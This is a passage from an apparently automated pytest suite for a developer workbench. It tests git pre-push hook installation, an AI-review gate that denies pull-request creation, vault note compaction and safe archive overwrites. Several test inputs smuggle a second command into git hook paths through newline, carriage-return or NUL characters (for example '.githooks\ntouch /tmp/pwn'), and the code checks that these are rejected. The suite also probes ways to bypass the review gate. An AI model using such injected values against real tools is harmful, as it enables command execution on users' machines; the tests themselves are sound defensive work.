 assert rc_arch31==0 and(d31/"new.txt").read_text()=="NEW_ARCHIVE\n";surviving_prec=list(tmp_path.rglob("precious.txt"));assert surviving_prec and surviving_prec[0].read_text()=="DO_NOT_DELETE\n"
 for bad_spec in(".githooks\ntouch /tmp/pwn",".githooks\rtouch /tmp/pwn",".githooks\x00evil"):
  raised=False
  try:_wbv31._wrapper_script(pp_bin,"none",external_hooks_dir=bad_spec)
  except ValueError:raised=True
  assert raised,f"_wrapper_script accepted {bad_spec!r}!"
 bare=tmp_path/"b31.git";repo=tmp_path/"code"/"p31";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_g(real_git,tmp_path,env,"init","-q","-b","main",str(repo));_setup_repo_cfg(repo,bare,env);(repo/"a.rs").write_text("pub fn a() {}\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks\necho INJECTED");r_nl_inst=_run_t([pp_bin,"install","--repo",str(repo)],env);assert r_nl_inst.returncode!=0;_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");fsm_p=repo/".git/hooks"/"fsmonitor-watchman";_stub(fsm_p,"#!/bin/sh\nexit 0\n");assert "fsmonitor-watchman" in _wbv31.find_shadowed_special_local_hooks(repo);fsm_p.unlink();loc_pp=repo/".git/hooks"/"pre-push";_stub(loc_pp,"#!/bin/sh\necho ENFORCING_HOOK >&2\nexit 1\n");assert _rc0([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);bak_p=repo/".git/hooks"/"pre-push.wb-chained";assert bak_p.is_file();bak_p.chmod(0o644);(repo/"b.rs").write_text("pub fn b() {}\n");_gac(repo,env,"b","b.rs");_stub_cdx_ok(tmp_path);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);r_dmg_push=_run_t([real_git,"-C",str(repo),"push","origin","main"],env);assert r_dmg_push.returncode!=0 and "lost execute permission" in r_dmg_push.stderr,r_dmg_push.stderr;assert _run_t([pp_bin,"uninstall","--repo",str(repo)],env).returncode!=0;bak_p.chmod(0o755);_run_ok([pp_bin,"uninstall","--repo",str(repo)],env,capture_output=True);loc_pp.write_text("#!/bin/sh\nexit 1\n");loc_pp.chmod(0o644);assert _rc0([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);assert _rc0([real_git,"-C",str(repo),"push","origin","main"],env);_run_ok([pp_bin,"uninstall","--repo",str(repo)],env,capture_output=True);loc_pp.unlink(missing_ok=True);plan_f=tmp_path/"plan31.md";plan_f.write_text("# Plan\n");assert _rc0([cr_bin,"--reviewer","codex","--kind","plan","--goal","p","--file",str(plan_f)],dict(env,CLAUDE_SESSION_ID="s31"))
 for bad_cwd in("","   ",None):rg_empty=_run_t([rg_sh],dict(env,CLAUDE_SESSION_ID="s31"),input=json.dumps({"session_id":"s31","cwd":bad_cwd,"tool_name":"Bash","tool_input":{"command":"gh pr create --title t"}}),);assert "deny" in rg_empty.stdout,(bad_cwd,rg_empty.stdout)
 _stub(tmp_path/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n- Fix item at x.rs:1\\n'\n");_g(real_git,repo,env,"checkout","-q","-b","feat-a","origin/main");(repo/"feat_a.rs").write_text("pub fn fa() {}\n");_gac(repo,env,"fa1","feat_a.rs");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);notes31=tmp_path/"notes31.md";notes31.write_text("Resolved R1 items.\n");_g(real_git,repo,env,"checkout","-q","-b","feat-b","origin/main");(repo/"feat_b.rs").write_text("pub fn fb() {}\n");_gac(repo,env,"fb1","feat_b.rs");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes31)],env);_g(real_git,repo,env,"checkout","-q","main");_g(real_git,repo,env,"merge","--ff-only","feat-b");assert _run_t([real_git,"-C",str(repo),"push","origin","main"],env).returncode!=0,"Unrelated feat-b qualified via feat-a Round-1 receipt!";_g(real_git,repo,env,"reset","--hard","origin/main");_g(real_git,repo,env,"checkout","-q","feat-a");(repo/"feat_a.rs").write_text("pub fn fa_v2() {}\n");_gac(repo,env,"fa2","feat_a.rs");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes31)],env);_g(real_git,repo,env,"checkout","-q","main");_g(real_git,repo,env,"merge","--ff-only","feat-a");assert _rc0([real_git,"-C",str(repo),"push","origin","main"],env);_g(real_git,repo,env,"checkout","-q","-b","perf-assets","origin/main");(repo/"assets").mkdir(exist_ok=True);(repo/"tools").mkdir(exist_ok=True)
 for idx_a in range(60):(repo/"assets"/f"mesh_{idx_a:02d}.glb").write_bytes(b"glTF\x00\x02\x00\x00"+bytes([idx_a]))
 for idx_t in range(15):(repo/"tools"/f"tool_{idx_t:02d}").write_text(f"#!/bin/sh\necho {idx_t}\n")
 _gac(repo,env,"many assets",".");cf_log=tmp_path/"catfile-count.log";wrap_git_dir=tmp_path/"count-git-bin";wrap_git_dir.mkdir();_stub(wrap_git_dir/"git",NL.join(["#!/usr/bin/env python3","import os, sys","if 'cat-file' in sys.argv:",f"    open({str(cf_log)!r}, 'a').write('1\\n')",f"os.execv({real_git!r}, [{real_git!r}] + sys.argv[1:])","",]),);old_path31=os.environ.get("PATH","");os.environ["PATH"]=f"{wrap_git_dir}:{old_path31}"
 try:t0_rd=_time31.perf_counter();_rl,_bd,_cd,_bo,_to,tr_oid=cr_mod.read_diff_detailed(str(repo),"origin/main...HEAD");dt_rd=_time31.perf_counter()-t0_rd
 finally:os.environ["PATH"]=old_path31
 cf_spawns=len(cf_log.read_text().splitlines())if cf_log.exists()else 0;assert cf_spawns<=2,f"Expected batched git cat-file (<= 2 spawns), got {cf_spawns}!";assert dt_rd<3.0 and tr_oid;(repo/"huge_dump.json").write_text('{"x": "'+("A"*200_000)+'"}\n');_gac(repo,env,"huge dump","huge_dump.json");orig_max_c=cr_mod.MAX_CHARS;cr_mod.MAX_CHARS=16_000
 try:_rl2,bd2,_cd2,_bo2,_to2,tr_oid2=cr_mod.read_diff_detailed(str(repo),"origin/main...HEAD")
 finally:cr_mod.MAX_CHARS=orig_max_c
 assert tr_oid2=="" and "INCOMPLETE PATCH COVERAGE" in bd2,(tr_oid2,bd2[:300])
def test_round32_codex_final_signoff(tmp_path:Path):
 import sys as _sys
 for sp32 in(str(REPO),str(REPO/"lib")):
  if sp32 not in _sys.path:_sys.path.insert(0,sp32)
 import wbvault as _wbvault32;import wbverify as _wbv32;env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");rg_sh=str(tmp_path/".local/share/factorio-workbench/hooks/review-gate.sh");arch_mod=_load_script("arch_r32",REPO/"bin"/"wb-archive-lab");cr_mod=_load_script("cr_r32",REPO/"bin"/"cross-review");s32=tmp_path/"s32-lab";s32.mkdir();(s32/"new.txt").write_text("NEW32\n");d32=tmp_path/"vault/Plans/d32-out";d32.mkdir(parents=True);(d32/"old.txt").write_text("OLD32\n");st32_dir=tmp_path/"st32"
 def _insert_in_displaced():stages=[p for p in(st32_dir/"archive-stage").iterdir()if ".wb-stage-" in p.name];assert len(stages)==1;(stages[0]/"concurrent_child.txt").write_text("KEEP_CHILD\n")
 import io as _io32,contextlib as _cl32;err_buf32=_io32.StringIO();old_va32,old_h32,old_st32=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tmp_path/"vault"),str(tmp_path),str(st32_dir)
 try:
  with _cl32.redirect_stderr(err_buf32):rc_a32=arch_mod.main([str(s32),str(d32),"--overwrite"],_before_cleanup_hook=_insert_in_displaced)
 finally:
  for ek,ev in(("VAULT_DIR",old_va32),("HOME",old_h32),("FACTORIO_WB_STATE",old_st32)):
   if ev is None:os.environ.pop(ek,None)
   else:os.environ[ek]=ev
 assert rc_a32==0 and(d32/"new.txt").read_text()=="NEW32\n";kept_c=list(st32_dir.rglob("concurrent_child.txt"));assert kept_c and kept_c[0].read_text()=="KEEP_CHILD\n";assert "warning:" in err_buf32.getvalue().lower();tx_h32=tmp_path/"tx-h32";tx_e32=dict(_ec(tx_h32),WB_INSTALL_TX_ID="live-tx-32");assert _rc0([str(REPO/"install.sh")],tx_e32);pend_f32=tx_h32/".cache/factorio-workbench/install-tx/pending.json";assert pend_f32.is_file();r_overlap=_run_t([str(REPO/"install.sh")],_ec(tx_h32));assert r_overlap.returncode!=0 and pend_f32.is_file();assert _rc0([str(REPO/"install.sh"),"check"],tx_e32)and not pend_f32.exists();bare=tmp_path/"b32.git";repo=tmp_path/"code/p32";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_g(real_git,tmp_path,env,"init","-q","-b","main",str(repo));_setup_repo_cfg(repo,bare,env);(repo/".githooks").mkdir();orig_trk_pp="#!/bin/sh\nexit 0\n";_stub(repo/".githooks/pre-push",orig_trk_pp);(repo/"cube.glb").write_bytes(b"glTF_CUBE_V1");(repo/"scene_glb_manifest.json").write_text(json.dumps({"files":["cube.glb"]})+"\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");assert _wbv32.verify_committed_tree_manifests(str(repo),check_disk_hashes=True)["ok"];(repo/"cube.glb").write_bytes(b"CORRUPTED_ON_DISK");assert not _wbv32.verify_committed_tree_manifests(str(repo),check_disk_hashes=True)["ok"];(repo/"cube.glb").unlink();assert not _wbv32.verify_committed_tree_manifests(str(repo),check_disk_hashes=True)["ok"];ext_f32=tmp_path/"ext_cube.glb";ext_f32.write_bytes(b"glTF_CUBE_V1");(repo/"cube.glb").symlink_to(ext_f32);assert not _wbv32.verify_committed_tree_manifests(str(repo),check_disk_hashes=True)["ok"];(repo/"cube.glb").unlink();(repo/"cube.glb").write_bytes(b"glTF_CUBE_V1");bad_ext_hd=tmp_path/"ext_h1\next_h2";_g(real_git,repo,env,"config","--local","core.hooksPath",str(bad_ext_hd));assert _run_t([pp_bin,"install","--repo",str(repo)],env).returncode!=0;_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");bad_ghome=tmp_path/"bad-ghome";bad_ghome.mkdir();_g(real_git,tmp_path,dict(env,HOME=str(bad_ghome)),"config","--file",str(bad_ghome/".gitconfig"),"core.hooksPath","/tmp/gh1\n/tmp/gh2");raised_g32=False
 try:_wbv32.resolve_global_configured_hooks_dir(bad_ghome)
 except RuntimeError:raised_g32=True
 assert raised_g32;wt32=tmp_path/"wt32-linked";_g(real_git,repo,env,"worktree","add","-q","-b","wt32-br",str(wt32),"main");_g(real_git,repo,env,"config","--local","core.hooksPath",str((repo/".githooks").resolve()));assert _rc0([pp_bin,"install","--repo",str(wt32)],env);assert(repo/".githooks/pre-push").read_text()==orig_trk_pp;assert not list((repo/".githooks").glob("pre-push.wb-chained*"));assert(repo/".git/wb-hooks/pre-push").is_file();_run_ok([pp_bin,"uninstall","--repo",str(wt32)],env,capture_output=True);_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");_stub(repo/".git/hooks/pre-push","#!/bin/sh\necho BLOCK_BY_ORIG >&2\nexit 1\n");assert _rc0([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);bak32=repo/".git/hooks/pre-push.wb-chained";bak32.unlink();ok_exe32=tmp_path/"allow-push.sh";_stub(ok_exe32,"#!/bin/sh\nexit 0\n");bak32.symlink_to(ok_exe32);(repo/"c32.rs").write_text("pub fn c32() {}\n");_gac(repo,env,"c32","c32.rs");_stub_cdx_ok(tmp_path);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);r_sym_bak=_run_t([real_git,"-C",str(repo),"push","origin","main"],env);assert r_sym_bak.returncode!=0 and "symlink" in r_sym_bak.stderr.lower(),r_sym_bak.stderr;bak32.unlink();_stub(bak32,"#!/bin/sh\nexit 0\n");_run_ok([pp_bin,"uninstall","--repo",str(repo)],env,capture_output=True);(repo/".git/hooks/pre-push").unlink(missing_ok=True);_g(real_git,repo,env,"reset","--hard","origin/main");notes32=tmp_path/"notes32.md";notes32.write_text("Addressed R1.\n");_g(real_git,repo,env,"checkout","-q","-b","feat-r1-bad","origin/main");(repo/"README.md").write_text("# v1\n");_gac(repo,env,"r1 bad","README.md")
 for bad_out in("No verdict header here","Verdict: ISSUES\n"):_stub(tmp_path/".local/bin/codex",f"#!/bin/sh\ncat >/dev/null\nprintf {bad_out!r}\n");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env)
 _stub(tmp_path/".local/bin/codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n- Still major at a:1\\n'\n");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes32)],env);_g(real_git,repo,env,"checkout","-q","main");_g(real_git,repo,env,"merge","--ff-only","feat-r1-bad");assert _run_t([real_git,"-C",str(repo),"push","origin","main"],env).returncode!=0;_g(real_git,repo,env,"reset","--hard","origin/main");_g(real_git,repo,env,"checkout","-q","feat-r1-bad");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);_g(real_git,repo,env,"reset","--hard","origin/main");(repo/"README.md").write_text("# completely unrelated feature touching README\n");_gac(repo,env,"unrelated rewrite","README.md");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes32)],env);_g(real_git,repo,env,"checkout","-q","main");_g(real_git,repo,env,"merge","--ff-only","feat-r1-bad");assert _run_t([real_git,"-C",str(repo),"push","origin","main"],env).returncode!=0;_g(real_git,repo,env,"reset","--hard","origin/main");_g(real_git,repo,env,"checkout","-q","-b","big-glbs","origin/main");big_pad=b"\x00"*(8_700_000)
 for gi in range(3):(repo/f"big_{gi}.glb").write_bytes(b"glTF\x00\x02"+bytes([gi])+big_pad)
 (repo/"extless_tool").write_text("#!/bin/sh\necho ok\n");_gac(repo,env,"big glbs",".");cf32=tmp_path/"cf32.log";wg32=tmp_path/"wg32";wg32.mkdir();_stub(wg32/"git",f"#!/usr/bin/env python3\nimport os, sys\nif 'cat-file' in sys.argv: open({str(cf32)!r}, 'a').write('1\\n')\nos.execv({real_git!r}, [{real_git!r}] + sys.argv[1:])\n");old_p32=os.environ.get("PATH","");os.environ["PATH"]=f"{wg32}:{old_p32}"
 try:_r32,_b32,_c32,_bo32,_to32,tr32=cr_mod.read_diff_detailed(str(repo),"origin/main...HEAD")
 finally:os.environ["PATH"]=old_p32
 assert tr32 and len(cf32.read_text().splitlines())==1;up_bare=tmp_path/"up32.git";_init_bare(up_bare,env);_g(real_git,repo,env,"remote","add","upstream",str(up_bare));_run_ok([real_git,"-C",str(repo),"push","-q","upstream","main"],dict(env,REVIEW_SKIP="seed"));_g(real_git,repo,env,"config","remote.upstream.gh-resolved","base");_g(real_git,repo,env,"checkout","-q","-b","fork-feat","upstream/main");(repo/"fork.rs").write_text("pub fn fk() {}\n");_gac(repo,env,"fk","fork.rs");_stub_cdx_ok(tmp_path);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","upstream/main...HEAD"],env);_g(real_git,repo,env,"config","branch.fork-feat.merge","refs/heads/custom-other");rg_custom_m=_run_t([rg_sh],env,input=json.dumps({"session_id":"s32","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}));assert "deny" in rg_custom_m.stdout,rg_custom_m.stdout;_g(real_git,repo,env,"config","branch.fork-feat.merge","refs/heads/main");_run_ok([real_git,"-C",str(repo),"push","-q","upstream","upstream/main:refs/heads/fork-feat"],dict(env,REVIEW_SKIP="seed"));rg_div_up=_run_t([rg_sh],env,input=json.dumps({"session_id":"s32","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}));assert "deny" in rg_div_up.stdout,rg_div_up.stdout;_run_ok([real_git,"-C",str(repo),"push","-q","upstream",":refs/heads/fork-feat"],dict(env,REVIEW_SKIP="seed"));_push_seed(repo,env,"fork-feat");rg_pub_fork=_run_t([rg_sh],env,input=json.dumps({"session_id":"s32","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}));assert rg_pub_fork.stdout=="",rg_pub_fork.stdout;vp32=tmp_path/"vault32";(vp32/"Projects").mkdir(parents=True);(vp32/"Projects/T32.md").write_text("# T32\n\n## Next session (start here)\n\n### 2026-12-26\n- keep\n\n### 2026-12-20\n- arch\n");(vp32/"Projects/T32 - History.md").write_text("# T32 - History\n\n## Archived Next-Session Blocks\n\nUnparsed stray line\n```md\n### 2026-12-20\n- arch\n```\n");rc_vc32,msg_vc32=_wbvault32.compact_project(vp32,"T32");assert rc_vc32==2 and "ambig" in msg_vc32.lower(),(rc_vc32,msg_vc32)
def test_round33_codex_final_signoff(tmp_path:Path):
 import sys as _sys
 for sp33 in(str(REPO),str(REPO/"lib")):
  if sp33 not in _sys.path:_sys.path.insert(0,sp33)
 import install as inst_mod33;import wbvault as _wbvault33;import wbverify as _wbv33;arch_mod=_load_script("arch_r33",REPO/"bin"/"wb-archive-lab");wbs_mod=_load_script("wbs_r33",REPO/"bin"/"wb-status");slash_fd=os.open("/",os.O_RDONLY|getattr(os,"O_DIRECTORY",0))
 try:assert arch_mod._is_dirfd_mount_crossing(slash_fd,"proc")is True
 finally:os.close(slash_fd)
 env=_ec(tmp_path);real_git=REAL_GIT;pre_repo=tmp_path/"code/pre-ptc-repo";pre_repo.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tmp_path,env,"init","-q","-b","main",str(pre_repo));_stub(pre_repo/".git/hooks/push-to-checkout","#!/bin/sh\nexit 0\n");_inst_ok(env);assert _wbv33.find_shadowed_special_local_hooks(pre_repo)==[];assert _wbv33._is_active_managed_pre_push(pre_repo/".git/hooks/pre-push");s33=tmp_path/"s33-lab";s33.mkdir();(s33/"new.txt").write_text("NEW33\n");d33=tmp_path/"vault/Plans/d33-out";(d33/"mounted_sub").mkdir(parents=True);(d33/"mounted_sub/mnt_file.txt").write_text("MOUNTED_DATA\n");st33=tmp_path/"st33";orig_mc=arch_mod._is_dirfd_mount_crossing;old_va33,old_h33,old_st33=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tmp_path/"vault"),str(tmp_path),str(st33)
 try:arch_mod._is_dirfd_mount_crossing=lambda pfd,nm,*a:(nm=="mounted_sub")or orig_mc(pfd,nm,*a);rc_pre_mnt=arch_mod.main([str(s33),str(d33),"--overwrite"]);assert rc_pre_mnt==2 and(d33/"mounted_sub/mnt_file.txt").read_text()=="MOUNTED_DATA\n";active_mnt=[False];arch_mod._is_dirfd_mount_crossing=lambda pfd,nm,*a:(active_mnt[0]and nm=="mounted_sub")or orig_mc(pfd,nm,*a);rc_post_mnt=arch_mod.main([str(s33),str(d33),"--overwrite"],_before_cleanup_hook=lambda:active_mnt.__setitem__(0,True));assert rc_post_mnt==0;assert list(st33.rglob("mnt_file.txt"))
 finally:
  arch_mod._is_dirfd_mount_crossing=orig_mc
  for ek,ev in(("VAULT_DIR",old_va33),("HOME",old_h33),("FACTORIO_WB_STATE",old_st33)):
   if ev is None:os.environ.pop(ek,None)
   else:os.environ[ek]=ev
 cr_bin=_lbin(tmp_path,"cross-review");pp_bin=_lbin(tmp_path,"wb-git-pre-push");rg_sh=str(tmp_path/".local/share/factorio-workbench/hooks/review-gate.sh");_stub_cdx_ok(tmp_path);pf33=tmp_path/"plan33.md";pf33.write_text("# Plan\n");assert _rc0([cr_bin,"--reviewer","codex","--kind","plan","--goal","p","--file",str(pf33)],dict(env,CLAUDE_SESSION_ID="s33",ORCA_PANE_KEY="p33",WB_HOOK_ADAPTER="antigravity"));rg_no_cwd=_run_t([rg_sh],dict(env,CLAUDE_SESSION_ID="s33"),input=json.dumps({"session_id":"s33","tool_name":"Bash","tool_input":{"command":"gh pr create --title t"}}));assert "deny" in rg_no_cwd.stdout,rg_no_cwd.stdout;rg_agy_no_cwd=_run_t([rg_sh],dict(env,ORCA_PANE_KEY="p33",WB_HOOK_ADAPTER="antigravity"),input=json.dumps({"hookEventName":"PreToolUse","conversationId":"c33","toolCall":{"name":"run_command","args":{"CommandLine":"gh pr create --title t"}}}));assert "deny" in rg_agy_no_cwd.stdout,rg_agy_no_cwd.stdout;long_dir=tmp_path/("d"*120)/("e"*120)/("f"*120)/("g"*120)/("h"*120);long_dir.mkdir(parents=True);long_hook=long_dir/"real-pre-push";_stub(long_hook,"#!/bin/sh\nexit 0\n");hd33=tmp_path/"hd33";hd33.mkdir();(hd33/"pre-push").symlink_to(long_hook);ext_h33=tmp_path/"ext-h33";ext_h33.mkdir();_stub(ext_h33/"pre-push","#!/bin/sh\nexit 0\n");_wbv33.install_pre_push_hook_at(hd33,pp_bin,external_hooks_dir=str(ext_h33));assert(hd33/"pre-push").stat().st_size>1100;ck33,ct33=_wbv33._read_recorded_chained_kind_and_target(hd33/"pre-push");assert ck33=="symlink" and ct33==str(long_hook);assert _wbv33._read_recorded_external_hooks_dir(hd33/"pre-push")==str(ext_h33);bare=tmp_path/"b33.git";repo=tmp_path/"code/p33";_init_bare(bare,env);_g(real_git,tmp_path,env,"init","-q","-b","main",str(repo));_setup_repo_cfg(repo,bare,env);(repo/"small.rs").write_text("pub fn s() {}\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"checkout","-q","-b","feat33","origin/main");(repo/"small.rs").write_text("pub fn s2() {}\n");_gac(repo,env,"s2","small.rs");_stub(tmp_path/".local/bin/codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: OK\\n### Major\\n- Contradictory major at small.rs:1\\n'\n");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);_g(real_git,repo,env,"checkout","-q","main");_g(real_git,repo,env,"merge","--ff-only","feat33");assert _run_t([real_git,"-C",str(repo),"push","origin","main"],env).returncode!=0;_g(real_git,repo,env,"reset","--hard","origin/main");_g(real_git,repo,env,"checkout","-q","feat33");_stub(tmp_path/".local/bin/codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n- Item at small.rs:1\\n'\n")
 assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);(repo/"new_subsystem.rs").write_text("pub fn big_unreviewed_expansion() {}\n");_gac(repo,env,"expand","new_subsystem.rs");notes33=tmp_path/"notes33.md";notes33.write_text("Notes.\n");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes33)],env);_g(real_git,repo,env,"checkout","-q","main");_g(real_git,repo,env,"merge","--ff-only","feat33");assert _run_t([real_git,"-C",str(repo),"push","origin","main"],env).returncode!=0;vp33=tmp_path/"vault33";(vp33/"Projects").mkdir(parents=True);(vp33/"Projects/Chron.md").write_text("# Chron\n\n## Next session (start here)\n\n### 2026-12-26\n- newest\n\n### 2026-12-18\n- older restored\n");(vp33/"Projects/Chron - History.md").write_text("# Chron - History\n\n## Archived Next-Session Blocks\n\n### 2026-12-22\n- middle existing\n");rc_ch1,_=_wbvault33.compact_project(vp33,"Chron");assert rc_ch1==0;htxt33=(vp33/"Projects/Chron - History.md").read_text();assert htxt33.index("2026-12-22")<htxt33.index("2026-12-18");(vp33/"Projects/Chron.md").write_text("# Chron\n\n## Next session (start here)\n\n### 2026-12-27\n- top\n\n### 2026-12-24\n- next\n");assert _wbvault33.compact_project(vp33,"Chron")[0]==0;(vp33/"Projects/Chron.md").write_text("# Chron\n\n## Next session (start here)\n\n- **2026-12-28 | Bullet**\n- **2026-12-25 | Mixed bullet**\n");assert _wbvault33.compact_project(vp33,"Chron")[0]==2;cf33=tmp_path/"shared33.json";cf33.write_text('{"v": 1}\n');inst_mod33._ACTIVE_PRE_SNAPSHOT={str(cf33):inst_mod33._snapshot_single_path(cf33)};inst_mod33._ACTIVE_POST_STATES={}
 try:
  cf33.write_text('{"v": 2}\n');inst_mod33._record_post_state(cf33);cf33.write_text('{"v": 999}\n');raised_ps=False
  try:inst_mod33._assert_shared_config_unchanged(cf33)
  except RuntimeError:raised_ps=True
  assert raised_ps
 finally:inst_mod33._ACTIVE_PRE_SNAPSHOT=None;inst_mod33._ACTIVE_POST_STATES=None
 snap_root33=tmp_path/"fake-snap";(snap_root33/"bin").mkdir(parents=True);launcher33=snap_root33/"bin/blender";_stub(launcher33,"#!/bin/sh\nexit 0\n")
 for rev_n,ver_s in(("rev1","4.3.0"),("rev2","4.4.0")):(snap_root33/"blender"/rev_n/"meta").mkdir(parents=True);(snap_root33/"blender"/rev_n/"meta/snap.yaml").write_text(f"name: blender\nversion: {ver_s}\n")
 cur_lnk=snap_root33/"blender/current";cur_lnk.symlink_to(snap_root33/"blender/rev1");fp_rev1=wbs_mod._exe_fingerprint(str(launcher33),snap_root=str(snap_root33));cur_lnk.unlink();cur_lnk.symlink_to(snap_root33/"blender/rev2");fp_rev2=wbs_mod._exe_fingerprint(str(launcher33),snap_root=str(snap_root33));assert fp_rev1!=fp_rev2
def test_round34_codex_final_signoff(tmp_path:Path):
 import sys as _sys,time as _t34
 for sp34 in(str(REPO),str(REPO/'lib')):
  if sp34 not in _sys.path:_sys.path.insert(0,sp34)
 import wbclean as _wbclean34;import wbvault as _wbvault34;import wbverify as _wbv34;arch_mod=_load_script('arch_r34',REPO/'bin'/'wb-archive-lab');cr_mod=_load_script('cr_r34',REPO/'bin'/'cross-review');mdir=tmp_path/'m34';(mdir/'sub').mkdir(parents=True);(mdir/'sub/f.txt').write_text('MNT\n');orig_stx=arch_mod._linux_statx_mnt_info;mfd=os.open(str(mdir),os.O_RDONLY|getattr(os,'O_DIRECTORY',0))
 try:
  arch_mod._linux_statx_mnt_info=lambda*a, **kw: (None,False);assert arch_mod._is_dirfd_mount_crossing(mfd,'sub')is True
 finally:arch_mod._linux_statx_mnt_info=orig_stx;os.close(mfd)
 h_rb=tmp_path/'h-rb34';env_rb=_ec(h_rb);real_git=REAL_GIT;p_rb=h_rb/'code/p-rb';p_rb.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tmp_path,env_rb,'init','-q','-b','main',str(p_rb));_stub(p_rb/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');r_chk_rb=_run_t([str(REPO/'install.sh'),'--check-after'],dict(env_rb,WB_SIMULATE_CHECK_FAIL='1'));assert r_chk_rb.returncode!=0;assert not(h_rb/'.local/bin/wb-git-pre-push').exists();assert not(p_rb/'.git/hooks/pre-push').exists();assert not(p_rb/'.git/hooks/.wb-preserved-hookspath.json').exists();assert _run_t([real_git,'-C',str(p_rb),'config','--local','--get','core.hooksPath'],env_rb).returncode!=0;assert(p_rb/'.git/hooks/push-to-checkout').is_file();h_lk=tmp_path/'h-lk34';env_lk=_ec(h_lk);p_ok1=h_lk/'code/01-ok';p_lk2=h_lk/'code/02-locked'
 for pr in(p_ok1,p_lk2):pr.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tmp_path,env_lk,'init','-q','-b','main',str(pr));_stub(pr/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n')
 (p_lk2/'.git/config.lock').write_text('locked\n');r_lk_inst=_run_t([str(REPO/'install.sh')],env_lk);(p_lk2/'.git/config.lock').unlink();assert r_lk_inst.returncode!=0;assert not(h_lk/'.gitconfig').exists()or 'hooksPath' not in(h_lk/'.gitconfig').read_text();assert not(p_ok1/'.git/hooks/pre-push').exists();assert _run_t([real_git,'-C',str(p_ok1),'config','--local','--get','core.hooksPath'],env_lk).returncode!=0
 for contra_txt in('Verdict: OK\n### Major\nThe installer deletes existing hooks.\n','Verdict: OK\nMajor: broken check at a.py:1\n','Verdict: OK\n**Major**\nProse finding without bullet.\n'):assert not cr_mod._is_consistent_ok(contra_txt),contra_txt;vt,hb,_=cr_mod.evaluate_review_verdict([cr_mod.ReviewerOutcome('codex','codex',None,'ok',contra_txt,'',0.1)],1,'gemini');assert vt=='issues' and hb is True,contra_txt
 assert cr_mod._changed_paths_for_range(str(p_rb),'bad_rev_1','bad_rev_2')is None;vp34=tmp_path/'vault34';(vp34/'Projects').mkdir(parents=True);orig_t34='# MixRev\n\n## Next session (start here)\n\n- **2026-12-26 | Keep bullet**\n- **2026-12-20 | Older bullet**\n';orig_h34='# MixRev - History\n\n## Archived Next-Session Blocks\n\n### 2026-12-28 Newer subheading\n- body\n';(vp34/'Projects/MixRev.md').write_text(orig_t34);(vp34/'Projects/MixRev - History.md').write_text(orig_h34);rc_mr,_=_wbvault34.compact_project(vp34,'MixRev');assert rc_mr==2;assert(vp34/'Projects/MixRev.md').read_text() ==orig_t34 and(vp34/'Projects/MixRev - History.md').read_text() ==orig_h34;env34=_ec(tmp_path/'h34');_inst_ok(env34);pp34=_lbin(tmp_path/'h34','wb-git-pre-push');hd34=tmp_path/'hd34';hd34.mkdir();huge_rel='/'.join(['seg_'+'x'*180] *12) +'/pre-push-real';(hd34/'pre-push').symlink_to(huge_rel);raised_ov=False
